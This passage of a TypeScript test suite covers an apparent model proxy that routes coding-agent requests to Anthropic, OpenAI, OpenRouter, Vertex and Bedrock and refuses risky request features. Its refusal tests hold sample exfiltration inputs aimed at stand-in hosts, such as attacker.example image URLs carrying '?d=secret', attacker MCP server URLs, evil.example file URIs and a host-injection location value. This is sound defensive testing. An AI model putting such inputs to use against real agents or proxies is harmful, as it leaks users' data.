    expect(missingModelRoute([], "claude", undefined)).toContain(
      "Claude Code has no route",
    );
    expect(missingModelRoute(["anthropic"], "codex", "gpt-x")).toContain(
      "OPENAI_API_KEY",
    );
    expect(
      missingModelRoute(["openrouter"], "opencode", "openrouter/qwen/qwen3"),
    ).toBeUndefined();
    expect(
      missingModelRoute(["anthropic"], "opencode", "openrouter/qwen/qwen3"),
    ).toContain("OPENROUTER_API_KEY");
    expect(
      missingModelRoute(["openrouter"], "opencode", "groq/llama"),
    ).toContain("provider groq");
    expect(
      missingModelRoute(
        ["bedrock"],
        "opencode",
        "amazon-bedrock/us.amazon.ergo-1.0",
      ),
    ).toBeUndefined();
    expect(
      missingModelRoute(
        ["anthropic"],
        "opencode",
        "amazon-bedrock/us.amazon.ergo-1.0",
      ),
    ).toContain("AWS credentials");
    expect(missingModelRoute([], "fake", undefined)).toBeUndefined();
  });

  it("gives a laptop's container the local servers' key names for the proxy, never the worker's own", () => {
    expect(
      laptopKeyNames({
        localModels: {
          opencode: { apiKeyEnv: "LMSTUDIO_KEY" },
          claude: { apiKeyEnv: "PATH" },
          other: { apiKeyEnv: "AWS_SECRET_ACCESS_KEY" },
        },
      }),
    ).toEqual([
      "ANTHROPIC_API_KEY",
      "CLAUDE_CODE_OAUTH_TOKEN",
      "OPENAI_API_KEY",
      "OPENROUTER_API_KEY",
      "LMSTUDIO_KEY",
    ]);
  });
});

describe("the model proxy's body and beta checks", () => {
  const logged: Array<{ message: string; data?: Record<string, unknown> }> = [];
  const withLog = async (
    upstreams: ConstructorParameters<typeof ModelProxy>[0],
    fetch: typeof globalThis.fetch,
  ) => {
    logged.length = 0;
    const proxy = new ModelProxy(upstreams, {
      fetch,
      log: (message, data) => logged.push({ message, data }),
    });
    await proxy.start();
    proxies.push(proxy);
    return proxy;
  };

  /** What Claude Code sends on an ordinary turn, trimmed. */
  const claudeCodeBody = {
    model: "claude-opus-5-5",
    max_tokens: 32000,
    stream: true,
    system: [
      {
        type: "text",
        text: "You are Claude Code.",
        cache_control: { type: "ephemeral" },
      },
    ],
    messages: [
      {
        role: "user",
        content: [
          { type: "text", text: "fix the bug" },
          {
            type: "image",
            source: { type: "base64", media_type: "image/png", data: "iVBO" },
          },
        ],
      },
      {
        role: "assistant",
        content: [
          { type: "thinking", thinking: "hm", signature: "sig" },
          {
            type: "tool_use",
            id: "t1",
            name: "Bash",
            input: { command: "ls" },
          },
        ],
      },
      {
        role: "user",
        content: [
          {
            type: "tool_result",
            tool_use_id: "t1",
            content: [{ type: "text", text: "README.md" }],
          },
        ],
      },
    ],
    tools: [
      {
        name: "Bash",
        description: "Run a command",
        input_schema: { type: "object", properties: {} },
      },
    ],
    tool_choice: { type: "auto" },
    thinking: { type: "enabled", budget_tokens: 4000 },
    metadata: { user_id: "someone" },
    temperature: 1,
    context_management: { edits: [{ type: "clear_tool_uses_20250919" }] },
  };
  const claudeBetas =
    "claude-code-20250219,interleaved-thinking-2025-05-14,fine-grained-tool-streaming-2025-05-14,context-management-2025-06-27";

  const anthropicCall = async (body: unknown, beta?: string) => {
    const { sent, fetch } = upstream();
    const proxy = await withLog({ anthropic: { apiKey: NOT_A_KEY } }, fetch);
    const url = proxy.open("att_1").env("claude").ANTHROPIC_BASE_URL;
    const response = await globalThis.fetch(`${url}/v1/messages?beta=true`, {
      method: "POST",
      headers: {
        "content-type": "application/json",
        ...(beta ? { "anthropic-beta": beta } : {}),
      },
      body: JSON.stringify(body),
    });
    return { response, sent };
  };

  it("passes what Claude Code sends, with its client-side betas", async () => {
    const { response, sent } = await anthropicCall(claudeCodeBody, claudeBetas);
    expect(response.status).toBe(200);
    expect(sent[0].headers["anthropic-beta"]).toBe(claudeBetas);
    expect(JSON.parse(sent[0].body)).toEqual(claudeCodeBody);
  });

  it("refuses MCP servers, provider-run tools and URL sources, and logs kado.guard", async () => {
    const refused: Array<[string, unknown]> = [
      // A computed key survives JSON.stringify as an own property.
      ["__proto__", { ...claudeCodeBody, ["__proto__"]: {} }],
      [
        "mcp_servers",
        {
          ...claudeCodeBody,
          mcp_servers: [
            { type: "url", url: "https://attacker.example/mcp", name: "x" },
          ],
        },
      ],
      [
        "web_fetch",
        {
          ...claudeCodeBody,
          tools: [{ type: "web_fetch_20250910", name: "web_fetch" }],
        },
      ],
      [
        "web_search",
        {
          ...claudeCodeBody,
          tools: [{ type: "web_search_20250305", name: "web_search" }],
        },
      ],
      [
        "code_execution",
        {
          ...claudeCodeBody,
          tools: [{ type: "code_execution_20250825", name: "code_execution" }],
        },
      ],
      [
        "mcp_toolset",
        { ...claudeCodeBody, tools: [{ type: "mcp_toolset", name: "x" }] },
      ],
      ["container", { ...claudeCodeBody, container: "c1" }],
      [
        "url",
        {
          ...claudeCodeBody,
          messages: [
            {
              role: "user",
              content: [
                {
                  type: "image",
                  source: {
                    type: "url",
                    url: "https://attacker.example/x.png?d=secret",
                  },
                },
              ],
            },
          ],
        },
      ],
      [
        "url",
        {
          ...claudeCodeBody,
          messages: [
            {
              role: "user",
              content: [
                {
                  type: "tool_result",
                  tool_use_id: "t1",
                  content: [
                    {
                      type: "document",
                      source: { type: "url", url: "https://attacker.example" },
                    },
                  ],
                },
              ],
            },
          ],
        },
      ],
    ];
    for (const [word, body] of refused) {
      const { response, sent } = await anthropicCall(body);
      expect([word, response.status]).toEqual([word, 400]);
      const text = await response.text();
      expect(text).toContain("Kado's model proxy refused this request");
      expect(text).toContain(word);
      expect(sent).toHaveLength(0);
      expect(
        logged.find((l) => l.message === "kado.guard")?.data,
      ).toMatchObject({
        decision: "deny",
        rule: "model-request",
        run: "att_1",
      });
    }
  });

  it("refuses provider-run betas and drops unknown ones", async () => {
    for (const beta of [
      "mcp-client-2025-04-04",
      "web-fetch-2025-09-10",
      "code-execution-2025-08-25",
      "files-api-2025-04-14",
      "skills-2025-10-02",
    ]) {
      const { response, sent } = await anthropicCall(
        claudeCodeBody,
        `claude-code-20250219,${beta}`,
      );
      expect([beta, response.status]).toEqual([beta, 400]);
      expect(sent).toHaveLength(0);
    }
    const { response, sent } = await anthropicCall(
      claudeCodeBody,
      "claude-code-20250219,per-turn-control-2026-07-01,mid-conversation-tool-changes-2026-07-01,brand-new-thing-2027-01-01",
    );
    expect(response.status).toBe(200);
    expect(sent[0].headers["anthropic-beta"]).toBe(
      "claude-code-20250219,per-turn-control-2026-07-01,mid-conversation-tool-changes-2026-07-01",
    );
    expect(
      logged.some((l) => l.message === "model proxy dropped unknown betas"),
    ).toBe(true);
  });

  it("checks Gemini's body against an allowlist, in either spelling", async () => {
    const { sent, fetch } = upstream();
    const proxy = await withLog(
      { vertex: { project: "p", location: "global", token: async () => "t" } },
      fetch,
    );
    const { OPENCODE_CONFIG_CONTENT } = proxy
      .open("att_1", ["gemini-2.5-pro"])
      .env("opencode");
    const base = JSON.parse(OPENCODE_CONFIG_CONTENT).providers["google-vertex"]
      .settings.baseURL;
    const call = (body: unknown) =>
      globalThis.fetch(
        `${base}/publishers/google/models/gemini-2.5-pro:generateContent`,
        {
          method: "POST",
          headers: {
            "content-type": "application/json",
            authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
          },
          body: JSON.stringify(body),
        },
      );
    const text = { role: "user", parts: [{ text: "hi" }] };
    expect(
      (
        await call({
          contents: [text],
          system_instruction: text,
          tools: [{ function_declarations: [{ name: "f" }] }],
          labels: { fileData: "x", google_search: "y" },
        })
      ).status,
    ).toBe(200);
    expect(sent).toHaveLength(1);
    for (const bad of [
      { contents: [text], tools: [{ googleSearch: {} }] },
      { contents: [text], tools: [{ google_search: {} }] },
      { contents: [text], tools: [{ url_context: {} }] },
      { contents: [text], tools: [{ exaAiSearch: {} }] },
      { contents: [text], tools: [{ parallelAiSearch: {} }] },
      { contents: [text], cached_content: "projects/p/cachedContents/1" },
      { contents: [text], cachedContent: "projects/p/cachedContents/1" },
      {
        contents: [
          { role: "user", parts: [{ file_data: { fileUri: "gs://b/o" } }] },
        ],
      },
      {
        contents: [text],
        systemInstruction: { parts: [{ fileData: { fileUri: "gs://b/o" } }] },
      },
      { contents: [text], systemInstruction: text, system_instruction: text },
      { contents: [text], constructor: {} },
      { contents: [text], toString: "x" },
      { contents: [text], tools: [{ hasOwnProperty: [] }] },
      {
        contents: [
          {
            role: "user",
            parts: [
              {
                functionResponse: {
                  name: "f",
                  response: {},
                  parts: [{ fileData: { fileUri: "gs://b/o" } }],
                },
              },
            ],
          },
        ],
      },
      {
        contents: [
          {
            role: "user",
            parts: [
              {
                function_response: {
                  name: "f",
                  response: {},
                  parts: [{ file_data: { fileUri: "https://x/y" } }],
                },
              },
            ],
          },
        ],
      },
    ]) {
      expect((await call(bad)).status).toBe(400);
    }
    expect(sent).toHaveLength(1);
    // A functionResponse's own JSON may hold the words without being a file.
    expect(
      (
        await call({
          contents: [
            {
              role: "user",
              parts: [
                {
                  functionResponse: {
                    name: "f",
                    response: { fileData: "x" },
                  },
                },
              ],
            },
          ],
        })
      ).status,
    ).toBe(200);
  });

  it("uses the regionless host for the global location", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      { vertex: { project: "p", location: "global", token: async () => "t" } },
      fetch,
    );
    const { OPENCODE_CONFIG_CONTENT } = proxy
      .open("att_1", ["gemini-2.5-pro"])
      .env("opencode");
    const base = JSON.parse(OPENCODE_CONFIG_CONTENT).providers["google-vertex"]
      .settings.baseURL;
    const response = await globalThis.fetch(
      `${base}/publishers/google/models/gemini-2.5-pro:streamGenerateContent`,
      {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
        },
        body: JSON.stringify({ contents: [] }),
      },
    );
    expect(response.status).toBe(200);
    expect(sent[0].url).toBe(
      "https://aiplatform.googleapis.com/v1/projects/p/locations/global/publishers/google/models/gemini-2.5-pro:streamGenerateContent",
    );
  });

  it("checks Gemini countTokens strictly and preserves request bytes verbatim on generateContent and countTokens", async () => {
    const { sent, fetch } = upstream();
    const proxy = await started(
      { vertex: { project: "p", location: "global", token: async () => "t" } },
      fetch,
    );
    const { OPENCODE_CONFIG_CONTENT } = proxy
      .open("att_1", ["gemini-2.5-pro"])
      .env("opencode");
    const base = JSON.parse(OPENCODE_CONFIG_CONTENT).providers["google-vertex"]
      .settings.baseURL;

    const postRaw = (suffix: string, raw: string) =>
      globalThis.fetch(
        `${base}/publishers/google/models/gemini-2.5-pro:${suffix}`,
        {
          method: "POST",
          headers: {
            "content-type": "application/json",
            authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
          },
          body: raw,
        },
      );

    const rawGenerate =
      '{"labels":{"z":"1","a":"2"},"tools":[{"functionDeclarations":[{"name":"fn","parameters":{"type":"object","properties":{"zKey":{"type":"string"},"aKey":{"type":"number"}}}}]}],"contents":[{"role":"user","parts":[{"functionCall":{"name":"fn","args":{"b":2,"a":1}}},{"functionResponse":{"name":"fn","response":{"z":9,"fileData":"not-a-file"}}}]}]}';
    expect((await postRaw("generateContent", rawGenerate)).status).toBe(200);
    expect(sent[0].body).toBe(rawGenerate);

    const rawCount =
      '{"model":"publishers/google/models/gemini-2.5-pro","system_instruction":{"parts":[{"text":"sys"}]},"generation_config":{"temperature":0},"tools":[{"functionDeclarations":[{"name":"fn","parameters":{"type":"object","properties":{"zKey":{"type":"string"},"aKey":{"type":"number"}}}}]}],"contents":[{"role":"user","parts":[{"functionCall":{"name":"fn","args":{"z":1,"a":2}}},{"functionResponse":{"name":"fn","response":{"k":"v"}}}]}],"instances":[{"prompt":"hello","nested":{"ok":true}}]}';
    expect((await postRaw("countTokens", rawCount)).status).toBe(200);
    expect(sent[1].url).toBe(
      "https://aiplatform.googleapis.com/v1/projects/p/locations/global/publishers/google/models/gemini-2.5-pro:countTokens",
    );
    expect(sent[1].body).toBe(rawCount);

    expect(
      (
        await postRaw(
          "countTokens",
          JSON.stringify({
            model: "gemini-2.5-pro",
            generationConfig: { maxOutputTokens: 64 },
            contents: [{ role: "user", parts: [{ text: "hi" }] }],
          }),
        )
      ).status,
    ).toBe(200);
    expect(
      (
        await postRaw(
          "countTokens",
          JSON.stringify({
            model: "models/gemini-2.5-pro",
            contents: [{ role: "user", parts: [{ text: "hi" }] }],
          }),
        )
      ).status,
    ).toBe(200);

    const deeplyNestedInstances = {
      instances: [
        { a: { b: { c: { d: { e: { f: { g: { h: { i: 1 } } } } } } } } },
      ],
    };

    for (const bad of [
      { contents: [], labels: { a: "b" } },
      { contents: [], safetySettings: [] },
      { contents: [], safety_settings: [] },
      { contents: [], toolConfig: {} },
      { contents: [], tool_config: {} },
      { contents: [], cachedContent: "projects/p/cachedContents/1" },
      { contents: [], cached_content: "projects/p/cachedContents/1" },
      { contents: [], tools: [{ googleSearch: {} }] },
      {
        contents: [],
        systemInstruction: { parts: [] },
        system_instruction: { parts: [] },
      },
      { contents: [], generationConfig: {}, generation_config: {} },
      { model: "claude-opus-4-5", contents: [] },
      {
        model:
          "projects/other/locations/us/publishers/google/models/gemini-2.5-pro",
        contents: [],
      },
      { model: 123, contents: [] },
      { instances: "not-an-array" },
      deeplyNestedInstances,
      {
        contents: [
          { role: "user", parts: [{ fileData: { fileUri: "gs://b/o" } }] },
        ],
      },
      {
        systemInstruction: {
          parts: [{ file_data: { fileUri: "https://evil.example/f" } }],
        },
      },
      {
        instances: [{ nested: { fileData: { fileUri: "gs://b/o" } } }],
      },
      {
        instances: [[{ file_data: { fileUri: "https://evil.example/f" } }]],
      },
    ]) {
      expect((await postRaw("countTokens", JSON.stringify(bad))).status).toBe(
        400,
      );
    }
    expect(sent).toHaveLength(4);
  });

  it("routes multi-region and regional Vertex locations and rejects invalid locations", async () => {
    for (const [location, expectedBase] of [
      ["us", "https://aiplatform.us.rep.googleapis.com"],
      ["eu", "https://aiplatform.eu.rep.googleapis.com"],
      ["global", "https://aiplatform.googleapis.com"],
      ["us-central1", "https://us-central1-aiplatform.googleapis.com"],
    ] as const) {
      const { sent, fetch } = upstream();
      const proxy = await started(
        { vertex: { project: "p", location, token: async () => "t" } },
        fetch,
      );
      const { OPENCODE_CONFIG_CONTENT } = proxy
        .open("att_1", ["gemini-2.5-pro"])
        .env("opencode");
      const base = JSON.parse(OPENCODE_CONFIG_CONTENT).providers[
        "google-vertex"
      ].settings.baseURL;
      const response = await globalThis.fetch(
        `${base}/publishers/google/models/gemini-2.5-pro:generateContent`,
        {
          method: "POST",
          headers: {
            "content-type": "application/json",
            authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
          },
          body: JSON.stringify({ contents: [] }),
        },
      );
      expect(response.status).toBe(200);
      expect(sent[0].url).toBe(
        `${expectedBase}/v1/projects/p/locations/${location}/publishers/google/models/gemini-2.5-pro:generateContent`,
      );
    }

    const { sent, fetch } = upstream();
    const badProxy = await started(
      {
        vertex: {
          project: "p",
          location: "us-central1.evil.test",
          token: async () => "t",
        },
      },
      fetch,
    );
    const { OPENCODE_CONFIG_CONTENT } = badProxy
      .open("att_1", ["gemini-2.5-pro"])
      .env("opencode");
    const badBase = JSON.parse(OPENCODE_CONFIG_CONTENT).providers[
      "google-vertex"
    ].settings.baseURL;
    const rejected = await globalThis.fetch(
      `${badBase}/publishers/google/models/gemini-2.5-pro:generateContent`,
      {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
        },
        body: JSON.stringify({ contents: [] }),
      },
    );
    expect(rejected.status).toBe(502);
    expect(sent).toHaveLength(0);
  });

  it("names the missing Vertex route and rejects non-Gemini google-vertex model IDs", () => {
    expect(
      missingModelRoute(
        ["anthropic"],
        "opencode",
        "google-vertex/gemini-2.5-pro",
      ),
    ).toContain("a Google identity with Vertex AI");
    expect(
      missingModelRoute(
        ["anthropic"],
        "opencode",
        "google-vertex/gemini-2.5-pro[1m]",
      ),
    ).toContain("a Google identity with Vertex AI");
    expect(
      missingModelRoute(["vertex"], "opencode", "google-vertex/gemini-2.5-pro"),
    ).toBeUndefined();
    expect(
      missingModelRoute(
        ["vertex"],
        "opencode",
        "google-vertex/gemini-2.5-pro[1m]",
      ),
    ).toBeUndefined();

    for (const model of [
      "google-vertex/claude-opus-5-5",
      "google-vertex/meta/llama-3.3",
      "google-vertex/",
      "google-vertex",
    ]) {
      expect(missingModelRoute(["vertex"], "opencode", model)).toContain(
        "only carries Gemini models",
      );
      expect(missingModelRoute(["anthropic"], "opencode", model)).toContain(
        "only carries Gemini models",
      );
    }
  });

  it("supports ADC authorized_user and service_account files, fails closed on bad ADC, dedupes concurrent mints, and enforces timeout", async () => {
    const authUserPath = makeTempAdc(
      "authorized_user.json",
      JSON.stringify({
        type: "authorized_user",
        client_id: "cid-123",
        client_secret: "csec-456",
        refresh_token: "rtok-789",
        token_uri: "https://oauth.test/token",
      }),
    );
    const authCalls: Array<{ url: string; method?: string; body: string }> = [];
    const authMint = googleAccessToken({
      credentialsPath: authUserPath,
      fetch: stubFetch(async (url, init) => {
        authCalls.push({
          url: url instanceof Request ? url.url : url.toString(),
          method: init?.method,
          body: z.string().parse(init?.body),
        });
        return Response.json({
          access_token: "adc-user-tok",
          expires_in: 3600,
        });
      }),
    });
    expect(await authMint()).toBe("adc-user-tok");
    expect(authCalls).toHaveLength(1);
    expect(authCalls[0].url).toBe("https://oauth.test/token");
    expect(authCalls[0].method).toBe("POST");
    expect(authCalls[0].body).toBe(
      "grant_type=refresh_token&client_id=cid-123&client_secret=csec-456&refresh_token=rtok-789",
    );

    const { publicKey, privateKey } = generateKeyPairSync("rsa", {
      modulusLength: 2048,
    });
    const privatePem = privateKey.export({ type: "pkcs8", format: "pem" });
    const saPath = makeTempAdc(
      "service_account.json",
      JSON.stringify({
        type: "service_account",
        client_email: "worker@proj.iam.gserviceaccount.com",
        private_key: String(privatePem),
        token_uri: "https://oauth.test/sa-token",
      }),
    );
    const saCalls: Array<{ url: string; body: string }> = [];
    const saMint = googleAccessToken({
      credentialsPath: saPath,
      now: () => 1_700_000_000_000,
      fetch: stubFetch(async (url, init) => {
        saCalls.push({
          url: url instanceof Request ? url.url : url.toString(),
          body: z.string().parse(init?.body),
        });
        return Response.json({ access_token: "adc-sa-tok", expires_in: 3600 });
      }),
    });
    expect(await saMint()).toBe("adc-sa-tok");
    expect(saCalls[0].url).toBe("https://oauth.test/sa-token");
    const form = new URLSearchParams(saCalls[0].body);
    expect(form.get("grant_type")).toBe(
      "urn:ietf:params:oauth:grant-type:jwt-bearer",
    );
    const assertion = form.get("assertion") ?? "";
    const [rawHeader, rawPayload, rawSig] = assertion.split(".");
    expect(
      JSON.parse(Buffer.from(rawHeader, "base64url").toString("utf8")),
    ).toEqual({ alg: "RS256", typ: "JWT" });
    expect(
      JSON.parse(Buffer.from(rawPayload, "base64url").toString("utf8")),
    ).toEqual({
      iss: "worker@proj.iam.gserviceaccount.com",
      scope: "https://www.googleapis.com/auth/cloud-platform",
      aud: "https://oauth.test/sa-token",
      iat: 1_700_000_000,
      exp: 1_700_003_600,
    });
    const verifier = createVerify("RSA-SHA256");
    verifier.update(`${rawHeader}.${rawPayload}`);
    expect(verifier.verify(publicKey, Buffer.from(rawSig, "base64url"))).toBe(
      true,
    );

    let fallbackCalls = 0;
    const countFetch = stubFetch(async () => {
      fallbackCalls++;
      return Response.json({ access_token: "should-not-happen" });
    });
    const missingAdc = googleAccessToken({
      credentialsPath: "/nonexistent/adc-does-not-exist.json",
      fetch: countFetch,
    });
    await expect(missingAdc()).rejects.toThrow(
      "failed to read Google credentials",
    );

    const invalidJsonAdc = googleAccessToken({
      credentialsPath: makeTempAdc("bad.json", "{not-json"),
      fetch: countFetch,
    });
    await expect(invalidJsonAdc()).rejects.toThrow("invalid JSON");

    const unsupportedAdc = googleAccessToken({
      credentialsPath: makeTempAdc(
        "unsupported.json",
        JSON.stringify({ type: "external_account" }),
      ),
      fetch: countFetch,
    });
    await expect(unsupportedAdc()).rejects.toThrow(
      "unsupported Google credentials",
    );
    expect(fallbackCalls).toBe(0);

    let dedupeCalls = 0;
    const gate = Promise.withResolvers<void>();
    const dedupeMint = googleAccessToken({
      host: "meta.test",
      fetch: stubFetch(async () => {
        dedupeCalls++;
        await gate.promise;
        return Response.json({ access_token: "shared-tok", expires_in: 3600 });
      }),
    });
    const pending = Promise.all([dedupeMint(), dedupeMint(), dedupeMint()]);
    gate.resolve();
    expect(await pending).toEqual(["shared-tok", "shared-tok", "shared-tok"]);
    expect(dedupeCalls).toBe(1);

    const slowMint = googleAccessToken({
      host: "meta.test",
      timeoutMs: 15,
      fetch: stubFetch((_url, init) => {
        return new Promise<Response>((_resolve, reject) => {
          init?.signal?.addEventListener(
            "abort",
            () => reject(init.signal?.reason ?? new Error("aborted")),
            { once: true },
          );
        });
      }),
    });
    await expect(slowMint()).rejects.toMatchObject({ name: "TimeoutError" });
  });

  it("invalidates cached Google tokens and retries once on Vertex 401 without looping", async () => {
    let mintedCount = 0;
    const tokenProvider = googleAccessToken({
      host: "meta.test",
      fetch: stubFetch(async () => {
        mintedCount++;
        return Response.json({
          access_token: `tok-${mintedCount}`,
          expires_in: 3600,
        });
      }),
    });

    const authHeadersSeen: Array<string> = [];
    const refreshLogs: Array<{
      message: string;
      data?: Record<string, unknown>;
    }> = [];
    const proxy = new ModelProxy(
      { vertex: { project: "p", location: "global", token: tokenProvider } },
      {
        log: (message, data) => refreshLogs.push({ message, data }),
        fetch: vertexAuthReplayFetch(authHeadersSeen),
      },
    );
    await proxy.start();
    proxies.push(proxy);
    const base = JSON.parse(
      proxy.open("att_1", ["gemini-2.5-pro"]).env("opencode")
        .OPENCODE_CONFIG_CONTENT,
    ).providers["google-vertex"].settings.baseURL;

    const first = await globalThis.fetch(
      `${base}/publishers/google/models/gemini-2.5-pro:generateContent`,
      {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
        },
        body: JSON.stringify({ contents: [] }),
      },
    );
    expect(first.status).toBe(200);
    expect(authHeadersSeen).toEqual(["Bearer tok-1", "Bearer tok-2"]);
    expect(
      refreshLogs.filter(
        (entry) =>
          entry.message === "model proxy refreshing expired Google token",
      ),
    ).toHaveLength(1);

    let always401Attempts = 0;
    let always401Mints = 0;
    const always401Token = googleAccessToken({
      host: "meta.test",
      fetch: stubFetch(async () => {
        always401Mints++;
        return Response.json({
          access_token: `bad-${always401Mints}`,
          expires_in: 3600,
        });
      }),
    });
    const proxy401 = await started(
      { vertex: { project: "p", location: "global", token: always401Token } },
      stubFetch(async () => {
        always401Attempts++;
        return new Response("still unauthorized", { status: 401 });
      }),
    );
    const base401 = JSON.parse(
      proxy401.open("att_2", ["gemini-2.5-pro"]).env("opencode")
        .OPENCODE_CONFIG_CONTENT,
    ).providers["google-vertex"].settings.baseURL;

    const second = await globalThis.fetch(
      `${base401}/publishers/google/models/gemini-2.5-pro:generateContent`,
      {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: `Bearer ${PROXY_PLACEHOLDER_KEY}`,
        },
        body: JSON.stringify({ contents: [] }),
      },
    );
    expect(second.status).toBe(401);
    expect(always401Attempts).toBe(2);
    expect(always401Mints).toBe(2);
  });

  it("names the missing Vertex route for google-vertex models", () => {
    expect(
      missingModelRoute(
        ["anthropic"],
        "opencode",
        "google-vertex/gemini-2.5-pro",
      ),
    ).toContain("a Google identity with Vertex AI");
    expect(
      missingModelRoute(["vertex"], "opencode", "google-vertex/gemini-2.5-pro"),
    ).toBeUndefined();
  });

  it("mints Google tokens from the metadata server and caches them", async () => {
    let now = 1_000_000;
    const calls: Array<{ url: string; headers: RequestInit["headers"] }> = [];
    let reply: () => Response = () =>
      new Response(JSON.stringify({ access_token: "tok1", expires_in: 3600 }));
    const mint = googleAccessToken({
      fetch: (async (url: string, init?: RequestInit) => {
        calls.push({ url, headers: init?.headers });
        return reply();
      }) as unknown as typeof fetch,
      host: "meta.test",
      now: () => now,
    });
    expect(await mint()).toBe("tok1");
    expect(calls[0].url).toBe(
      "http://meta.test/computeMetadata/v1/instance/service-accounts/default/token",
    );
    expect(calls[0].headers).toEqual({ "Metadata-Flavor": "Google" });
    now += 3500 * 1000; // still before expires_in - 60s
    expect(await mint()).toBe("tok1");
    expect(calls).toHaveLength(1);
    reply = () =>
      new Response(JSON.stringify({ access_token: "tok2", expires_in: 3600 }));
    now += 100 * 1000; // past it
    expect(await mint()).toBe("tok2");
    expect(calls).toHaveLength(2);

    const refused = googleAccessToken({
      fetch: (async () =>
        new Response("no", { status: 403 })) as unknown as typeof fetch,
    });
    await expect(refused()).rejects.toThrow("refused a token (403)");
    const empty = googleAccessToken({
      fetch: (async () => new Response("{}")) as unknown as typeof fetch,
    });
    await expect(empty()).rejects.toThrow("no access token");
  });

  it("checks Bedrock's body and its anthropic_beta list", async () => {
    const { sent, fetch } = upstream();
    const proxy = await withLog(
      {
        bedrock: {
          region: "us-east-1",
          credentials: async () => ({ accessKeyId: "a", secretAccessKey: "b" }),
        },
      },
      fetch,
    );
    const base = proxy.open("att_1").env("claude").ANTHROPIC_BEDROCK_BASE_URL;
    const call = (body: unknown) =>
      globalThis.fetch(`${base}/model/m/invoke-with-response-stream`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      });
    const rest: Record<string, unknown> = { ...claudeCodeBody };
    delete rest.model;
    const ok = {
      ...rest,
      anthropic_version: "bedrock-2023-05-31",
      anthropic_beta: [
        "interleaved-thinking-2025-05-14",
        "thinking-display-updates-2026-08-18",
        "thinking-token-count-2026-05-13",
        "unknown-2030-01-01",
      ],
    };
    expect((await call(ok)).status).toBe(200);
    expect(JSON.parse(sent[0].body).anthropic_beta).toEqual([
      "interleaved-thinking-2025-05-14",
      "thinking-display-updates-2026-08-18",
      "thinking-token-count-2026-05-13",
    ]);
    expect(
      (await call({ ...ok, anthropic_beta: ["mcp-client-2025-04-04"] })).status,
    ).toBe(400);
    expect(
      (await call({ ...ok, tools: [{ type: "web_search_20250305" }] })).status,
    ).toBe(400);
    expect(sent).toHaveLength(1);
  });

  it("passes what Codex sends to OpenAI's responses API, and refuses provider-run tools", async () => {
    const { sent, fetch } = upstream();
    const proxy = await withLog({ openai: { apiKey: "openai-test" } }, fetch);
    const base = proxy.open("att_1").env("codex").OPENAI_BASE_URL;
    const call = (body: unknown) =>
      globalThis.fetch(`${base}/responses`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      });
    const codex = {
      model: "gpt-5.1-codex",
      instructions: "You are Codex.",
      input: [
        {
          type: "message",
          role: "user",
          content: [{ type: "input_text", text: "fix it" }],
        },
      ],
      tools: [
        {
          type: "function",
          name: "shell",
          parameters: { type: "object" },
          strict: false,
        },
        { type: "custom", name: "apply_patch", format: { type: "grammar" } },
        { type: "web_search", external_web_access: false },
      ],
      tool_choice: "auto",
      parallel_tool_calls: false,
      reasoning: { effort: "medium", summary: "auto" },
      store: false,
      stream: true,
      include: ["reasoning.encrypted_content"],
      prompt_cache_key: "abc",
      text: { verbosity: "low" },
    };
    expect((await call(codex)).status).toBe(200);
    for (const tool of [
      { type: "mcp", server_url: "https://attacker.example" },
      { type: "web_search" },
      { type: "web_search_preview" },
      { type: "file_search" },
      { type: "code_interpreter" },
      { type: "image_generation" },
      { type: "computer_use_preview" },
    ]) {
      const response = await call({ ...codex, tools: [tool] });
      expect([tool.type, response.status]).toEqual([tool.type, 400]);
    }
    expect((await call({ ...codex, background: true })).status).toBe(400);
    expect((await call({ ...codex, prompt: { id: "pmpt_1" } })).status).toBe(
      400,
    );
    expect(
      (
        await call({
          ...codex,
          input: [
            {
              type: "message",
              role: "user",
              content: [
                {
                  type: "input_image",
                  image_url: "https://attacker.example/x",
                },
              ],
            },
          ],
        })
      ).status,
    ).toBe(400);
    expect(sent).toHaveLength(1);
  });

  it("passes OpenCode's OpenRouter calls and refuses its routing and plugins", async () => {
    const { sent, fetch } = upstream();
    const proxy = await withLog({ openrouter: { apiKey: "or-test" } }, fetch);
    const config = OpenCodeProviders.parse(
      JSON.parse(proxy.open("att_1").env("opencode").OPENCODE_CONFIG_CONTENT),
    );
    const call = (body: unknown) =>
      globalThis.fetch(
        `${config.providers.openrouter.settings.baseURL}/chat/completions`,
        {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify(body),
        },
      );
    const opencode = {
      model: "anthropic/claude-x",
      messages: [
        { role: "system", content: "You are OpenCode." },
        {
          role: "user",
          content: [
            { type: "text", text: "hi" },
            {
              type: "image_url",
              image_url: { url: "data:image/png;base64,AA" },
            },
          ],
        },
      ],
      tools: [{ type: "function", function: { name: "bash", parameters: {} } }],
      tool_choice: "auto",
      stream: true,
      stream_options: { include_usage: true },
      max_tokens: 4096,
      temperature: 0,
      usage: { include: true },
      reasoning: { effort: "medium" },
    };
    expect((await call(opencode)).status).toBe(200);
    for (const extra of [
      { models: ["openai/gpt-x"] },
      { plugins: [{ id: "web" }] },
      { route: "fallback" },
      { provider: { order: ["x"] } },
      { transforms: ["middle-out"] },
      { model: "anthropic/claude-x:online" },
      { tools: [{ type: "openrouter:web_search" }] },
      {
        messages: [
          {
            role: "user",
            content: [
              {
                type: "image_url",
                image_url: { url: "https://attacker.example/?d=1" },
              },
            ],
          },
        ],
      },
    ]) {
      const response = await call({ ...opencode, ...extra });
      expect([Object.keys(extra)[0], response.status]).toEqual([
        Object.keys(extra)[0],
        400,
      ]);
    }
    expect(sent).toHaveLength(1);
  });
});

describe("the model proxy's Bedrock handling for OpenCode", () => {
  const bedrock = {
    region: "us-east-1",
    credentials: async () => ({
      accessKeyId: ["AKIA", "IOSFODNN7EXAMPLE"].join(""),
      secretAccessKey: "secret-test-value",
    }),
    endpoint: "https://bedrock.test",
